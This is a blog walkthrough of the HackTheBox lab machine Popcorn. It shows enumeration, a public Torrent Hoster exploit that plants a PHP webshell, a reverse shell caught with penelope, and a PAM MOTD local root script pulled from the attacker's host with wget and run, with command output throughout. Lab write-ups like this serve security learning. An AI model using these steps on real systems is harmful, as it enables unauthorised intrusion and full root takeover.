---
title: "Hackthebox Popcorn Walkthrough"
description: "Hackthebox Popcorn Walkthrough"
date: 2026-12-06 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Popcorn,Walkthrough,Linux]
image :
    path : /assets/img/popcorn/banner.png
---

- Popcorn is a Linux Medium Level Machine . it hosts an old torrent hoster application that lets me upload a torrent and then abuse the screenshot upload to drop a php webshell , giving me a shell as www-data . from there the box is running a very old kernel so i use the dirty cow / pam motd local root exploit to escalate to root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Popcorn]
└─$ nmap -sC -sV -p- 10.129.4.56 --min-rate=5000 -oN popcorn.nmap
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 5.1p1 Debian 6ubuntu2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.2.12
|_http-title: Did not follow redirect to http://popcorn.htb/
```

- so only ssh and a very old apache are open , i added popcorn.htb to my hosts file .

![](/assets/img/popcorn/20260103233233.png)

![](/assets/img/popcorn/20260103233401.png)

- i ran feroxbuster and found a `torrent` directory along with a lot of listable folders .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Popcorn]
└─$ feroxbuster --url http://popcorn.htb/
http://popcorn.htb/torrent/
http://popcorn.htb/torrent/admin/
http://popcorn.htb/torrent/upload/
http://popcorn.htb/torrent/users/
http://popcorn.htb/rename/
```

![](/assets/img/popcorn/20260103233651.png)

![](/assets/img/popcorn/20260103234118.png)

![](/assets/img/popcorn/20260103234141.png)

![](/assets/img/popcorn/20260103234202.png)

- the torrent hoster lets me register and upload a torrent , and each torrent has a screenshot upload which looked like a nice place for a file upload abuse . i found a public exploit for it .

`https://github.com/Anon-Exploiter/exploits/blob/master/torrent_hoster_unauthenticated_rce.py`

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the exploit uploads a torrent , grabs its id and then uploads a php webshell as the screenshot , bypassing the content type check .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Popcorn]
└─$ python2 rce.py --url http://popcorn.htb/torrent/
[#] Browsing torrents on the website
[~] Found the following torrents with IDs:
723bc28f9b6f924cca68ccdff96b6190566ca6b4
[#] Uploading WebShell
[$] Whoa, we got a shell dude! Spawning Console!!!
[&] Shell Uploaded: http://popcorn.htb/torrent//upload/723bc28f9b6f924cca68ccdff96b6190566ca6b4.php?c=
$ whoami
www-data
```

- i upgraded to a proper tty and read the user flag from george home .

```
$ python3 -c 'import pty; pty.spawn("/bin/bash")'
$ cat /home/george/user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- the box is running a very old ubuntu kernel so i went for a local root exploit . the PAM MOTD exploit works nicely here .

`https://www.exploit-db.com/exploits/14339`

- the shell was not very stable so i used penelope to catch a cleaner reverse shell first .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Popcorn]
└─$ penelope -p 1234
[+] Got reverse shell from popcorn~10.129.4.56-Linux-i686 😍️ Assigned SessionID <1>
[+] Shell upgraded successfully using /usr/bin/python! 💪
www-data@popcorn:/var/www/torrent/upload$
```

- then i pulled the exploit script over and ran it , which set up an ssh key and dropped me to root with the password `toor` .

```
www-data@popcorn:/tmp$ wget http://10.10.14.39:8000/exploit.sh
www-data@popcorn:/tmp$ chmod +x exploit.sh
www-data@popcorn:/tmp$ ./exploit.sh
[*] Ubuntu PAM MOTD local root
[*] SSH key set up
[+] owned: /etc/passwd
[+] owned: /etc/shadow
[+] Success! Use password toor to get root
Password:
root@popcorn:/tmp# whoami
root
root@popcorn:/tmp# cat /root/root.txt
```

![](/assets/img/popcorn/20260104000842.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
